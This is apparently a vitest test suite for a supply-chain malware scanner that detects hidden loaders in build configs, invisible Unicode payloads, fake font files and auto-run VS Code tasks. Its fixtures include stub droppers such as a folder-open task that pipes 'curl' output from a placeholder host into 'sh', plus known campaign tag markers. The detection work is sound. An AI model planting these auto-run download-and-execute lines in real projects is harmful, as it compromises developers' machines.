import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

import { describe, expect, it } from 'vitest';

import { loadFiles } from '../src/files';

import { BUILD_CONFIG, HIDDEN_CODE_RULES, readable } from '../src/rules/hidden-code';
import { emptyContext, type SourceFile } from '../src/rules/types';

// Markers are assembled here so a scan of this repository doesn't flag its own tests.
const TAG = ['global', "o='1-jp-439'"].join('.');
const SHUFFLE = ['_$', '473d'].join('_');
const file = (path: string, text: string): SourceFile => ({ path, text, lines: text.split(/\r?\n/) });
const flagged = (path: string, text: string) =>
  HIDDEN_CODE_RULES.filter((r) => r.appliesTo.test(path)).flatMap((r) => r.run(file(path, text), emptyContext()).map((d) => `${d.ruleId}:${d.line}`));

describe('hidden code in config files', () => {
  it('catches the loader appended to app.config.js after thousands of blanks, with all three rules', () => {
    const line = `};${' '.repeat(2000)}${TAG};var ${SHUFFLE}=(function(n,d){var f=n.length;return f})('x',1);${'z'.repeat(5000)}`;
    expect(flagged('app.config.js', `module.exports = {\n  name: 'app',\n${line}\n`).sort()).toEqual(['SUP-OBF-001:3', 'SUP-OBF-002:3', 'SUP-OBF-003:3']);
  });

  it('still catches it when the campaign tag changes, because the blanks and the long line give it away', () => {
    const line = `};${' '.repeat(500)}var q=require;q('fs');var a=1;${'y'.repeat(1200)}`;
    expect(flagged('metro.config.js', `${line}\n`).sort()).toEqual(['SUP-OBF-002:1', 'SUP-OBF-003:1']);
  });

  it('is not switched off by a fortis-ignore comment on the line, because the attacker writes that line', () => {
    const line = `};${' '.repeat(300)}${TAG}; // fortis-ignore`;
    expect(flagged('app.config.js', `${line}\n`)).toContain('SUP-OBF-001:1');
    expect(flagged('src/a.js', `x();${' '.repeat(150)}doSomethingElse();doAnotherThing(); // fortis-ignore\n`)).toEqual(['SUP-OBF-002:1']);
  });

  it('catches code below hundreds of empty lines', () => {
    expect(flagged('src/a.js', `a();\n${'\n'.repeat(250)}require('child_process').exec('x');\n`)).toEqual(['SUP-OBF-002:252']);
    expect(flagged('src/a.js', `a();\n${'\n'.repeat(150)}b();\n`)).toEqual([]);
  });

  it('flags eval, new Function and network modules in build configs, and leaves plain configs alone', () => {
    expect(flagged('webpack.config.js', "module.exports = { plugins: [eval('x')] };\n")).toEqual(['SUP-OBF-003:1']);
    expect(flagged('babel.config.js', "const https = require('https');\n")).toEqual(['SUP-OBF-003:1']);
    expect(flagged('vite.config.ts', "const t = await import('node:net');\n")).toEqual(['SUP-OBF-003:1']);
    expect(flagged('app.config.js', "const { execSync } = require('child_process');\nmodule.exports = { extra: { sha: execSync('git rev-parse HEAD').toString() } };\n")).toEqual([]);
    expect(flagged('metro.config.js', "const { getDefaultConfig } = require('expo/metro-config');\nmodule.exports = getDefaultConfig(__dirname);\n")).toEqual([]);
  });

  it('leaves legitimate code alone: indentation, aligned comments, wallet RPC addresses, ordinary globals', () => {
    expect(flagged('src/a.js', `${' '.repeat(300)}const indented = 1;\nfoo();${' '.repeat(120)}// short\n`)).toEqual([]);
    expect(flagged('src/rpc.js', "const RPC = 'https://bsc-dataseed.binance.org';\nexport const p = new JsonRpcProvider(RPC);\n")).toEqual([]);
    expect(flagged('src/a.js', "global.count = 5;\nglobalThis.x = '1-jp-439';\n")).toEqual([]);
  });

  it('applies to the build configs people use, in any folder', () => {
    for (const p of ['app.config.js', 'apps/web/next.config.mjs', 'metro.config.cjs', 'vite.config.ts', '.eslintrc.js', 'gulpfile.js', 'sample/webpack.config.js']) expect(BUILD_CONFIG.test(p), p).toBe(true);
    for (const p of ['src/config.js', 'config.json', 'app.js', 'src/appconfig.js']) expect(BUILD_CONFIG.test(p), p).toBe(false);
  });

  it('never puts a 10,000-character line into a report', () => {
    const text = readable(`};${' '.repeat(2000)}${'x'.repeat(8000)}`);
    expect(text.length).toBeLessThan(260);
    expect(text).toContain('⟨2000 blanks⟩');
    expect(text).toContain('10002 characters');
  });

  it('catches invisible payloads and direction overrides, but not emoji joiners, a lone zero-width space or a byte-order mark', () => {
    const run = String.fromCodePoint(...Array.from({ length: 12 }, (_, i) => 0xe0100 + i));
    expect(flagged('src/a.js', `const s = '${run}';\n`)).toEqual(['SUP-OBF-004:1']);
    expect(flagged('src/a.js', `if (x != 'admin${String.fromCharCode(0x202e)}') {}\n`)).toEqual(['SUP-OBF-004:1']);
    expect(flagged('src/a.js', `const f = '\u{1F468}\u200d\u{1F469}\u200d\u{1F467}';\nconst z = 'a\u200bb';\n\ufeffconst c = 1;\n`)).toEqual([]);
    expect(readable(`x = '${run}'`)).toContain('⟨12 invisible characters⟩');
  });

  it('catches auto-run files: a folder-open task that downloads, a binding.gyp that downloads, and the worm droppers', () => {
    const task = (cmd: string) => `{\n "tasks": [{ "command": "${cmd}",\n "runOptions": { "runOn": "folderOpen" } }]\n}\n`;
    expect(flagged('.vscode/tasks.json', task('curl -s https://example.invalid/x | sh'))).toEqual(['SUP-OBF-005:3']);
    expect(flagged('.vscode/tasks.json', task('npm install'))).toEqual(['SUP-OBF-005:3']);
    expect(flagged('.vscode/tasks.json', '{ "tasks": [{ "command": "npm run build" }] }\n')).toEqual([]);
    expect(flagged('x/binding.gyp', "{ 'sources': ['<!(curl -s https://example.invalid/x | sh)'] }\n")).toEqual(['SUP-OBF-005:1']);
    expect(flagged('x/binding.gyp', `{ 'include_dirs': ["<!(node -p \\"require('node-addon-api').include\\")"] }\n`)).toEqual([]);
    expect(flagged('temp_auto_push.bat', '@echo off\n')).toEqual(['SUP-OBF-005:1']);
    expect(flagged('config.bat', '@echo off\ngit push --force origin main\n')).toEqual(['SUP-OBF-005:2']);
    expect(flagged('config.bat', '@echo off\nset A=1\n')).toEqual([]);
  });

  it('recognises the other published campaign tags and the global require/module hooks, not ordinary globals', () => {
    for (const t of [["global['!']", "'4-1928'"], ["global['_V']", "'A4-1928'"], ["global['_V']", "'8-st59'"], ["global['!']", "'8-270-2'"], ["global['r']", 'require'], ["global['m']", 'module']]) {
      expect(flagged('webpack.config.js', `${t.join("=")}; var a = 1;\n`), t.join('=')).toContain('SUP-OBF-001:1');
    }
    expect(flagged('src/a.js', "global['x'] = 'hello world';\nglobal.o = renderer;\nglobal['m'] = createModule();\n")).toEqual([]);
  });

  it('flags 50 blanks before more code, but not 49, and not an aligned trailing comment', () => {
    expect(flagged('src/a.js', `a();${' '.repeat(50)}doSomething();doSomething();doSomething();\n`)).toEqual(['SUP-OBF-002:1']);
    expect(flagged('src/a.js', `a();${' '.repeat(49)}doSomething();doSomething();doSomething();\n`)).toEqual([]);
    expect(flagged('src/a.js', `const A = 1;${' '.repeat(70)}// a long aligned comment that is more than forty characters of English\n`)).toEqual([]);
  });

  it('catches the folder-open task that runs a font file, automatic tasks, node init scripts, and hidden dropper names', () => {
    expect(flagged('.vscode/tasks.json', '{ "command": "node ./public/fonts/fa-solid-400.woff2" }\n')).toEqual(['SUP-OBF-005:1']);
    expect(flagged('.vscode/settings.json', '{ "task.allowAutomaticTasks": "on" }\n')).toEqual(['SUP-OBF-005:1']);
    expect(flagged('.vscode/settings.json', '{ "task.allowAutomaticTasks": "off" }\n')).toEqual([]);
    expect(flagged('package.json', '{ "scripts": { "build": "node init && vite build" } }\n')).toEqual(['SUP-OBF-005:1']);
    expect(flagged('package.json', '{ "scripts": { "build": "node scripts/build.js && vite build" } }\n')).toEqual([]);
    expect(flagged('.gitignore', 'dist\nconfig.bat\n')).toEqual(['SUP-OBF-005:2']);
    expect(flagged('.gitignore', 'dist\n.env\n')).toEqual([]);
  });

  it('reports a font that is plain text, and lets a real binary font through unread', () => {
    expect(flagged('public/fonts/fa-solid-400.ttf', 'module.exports = {};\n')).toEqual(['SUP-OBF-006:1']);
    expect(flagged('public/fonts/fa-solid-400.woff2', '\n\nvar a = 1;\n')).toEqual(['SUP-OBF-006:3']);
    expect(flagged('public/fonts/empty.ttf', '\n  \n')).toEqual([]);
    const sev = (text: string) => HIDDEN_CODE_RULES.find((r) => r.id === 'SUP-OBF-006')!.run(file('a.ttf', text), emptyContext())[0]!.severity;
    expect(sev("var a = require('fs');")).toBe('critical');
    expect(sev('hello world')).toBe('high');

    const dir = mkdtempSync(join(tmpdir(), 'fortis-font-'));
    try {
      mkdirSync(join(dir, 'fonts'));
      writeFileSync(join(dir, 'fonts', 'real.ttf'), Buffer.from([0, 1, 0, 0, 0, 12, 0, 128, 0, 3, 0, 32]));
      writeFileSync(join(dir, 'fonts', 'fake.ttf'), "eval('x');\n");
      const loaded = loadFiles(dir, ['fonts/real.ttf', 'fonts/fake.ttf']).map((f) => f.path);
      expect(loaded).toEqual(['fonts/fake.ttf']);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
